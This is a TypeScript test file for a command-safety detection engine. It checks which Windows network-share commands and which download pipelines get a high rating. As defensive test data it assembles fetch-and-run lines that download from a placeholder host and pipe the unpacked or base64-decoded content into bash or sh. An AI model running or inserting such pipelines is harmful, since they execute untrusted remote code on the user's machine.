// Copyright 2026 The SafetyCatch Authors
// SPDX-License-Identifier: Apache-2.0
//
// Detection engine 0.1.29 as the guard sees it: everyday administration commands for shares on the
// local network are no longer rated high (the guard would have rewritten them on the clipboard), and
// the "download, unpack, run" shape reaches the engine and is rated high. The commands are harmless
// and put together from pieces.

import assert from 'node:assert/strict';
import { test } from 'node:test';

import { analyzeCommand } from 'safetycatch-engine';

import { looksLikeCommand } from '../src/core/prefilter.ts';

const B = String.fromCharCode(92);
const UNC = B + B;
const GET = ['cu', 'rl'].join('');
const serious = (text: string): boolean => ['high', 'critical'].includes(analyzeCommand(text).level);

test('engine 0.1.29: commands for shares on the local network are not rated high', () => {
  for (const text of [
    `net use Z: ${UNC}fileserver${B}share`,
    `pushd ${UNC}nas${B}media`,
    `robocopy ${UNC}192.168.1.20${B}backup D:${B}backup /MIR`,
    `msiexec /i ${UNC}fileserver${B}apps${B}tool.msi`,
    'certutil -decode cert.b64 cert.cer',
    `rundll32 printui.dll,PrintUIEntry /in /n ${UNC}printserver${B}HP-Floor2`,
  ]) {
    assert.equal(serious(text), false, text);
  }
});

test('engine 0.1.29: a download that is unpacked or decoded on its way into a shell passes the pre-check and is rated high', () => {
  for (const text of [[`${GET} -fsSL https://example.test/a.gz`, 'gunzip', 'bash'].join(' | '), [`${GET} -s https://example.test/a.txt`, 'base64 -d', 'sh'].join(' | ')]) {
    assert.equal(looksLikeCommand(text).pass, true, text);
    assert.equal(serious(text), true, text);
  }
});

test('engine 0.1.29: the same shares on the internet are still rated high', () => {
  assert.equal(serious(`start ${UNC}203.0.113.5${B}share${B}a.lnk`), true);
  assert.equal(serious(`net use Z: https://files.example.test/dav`), true);
});
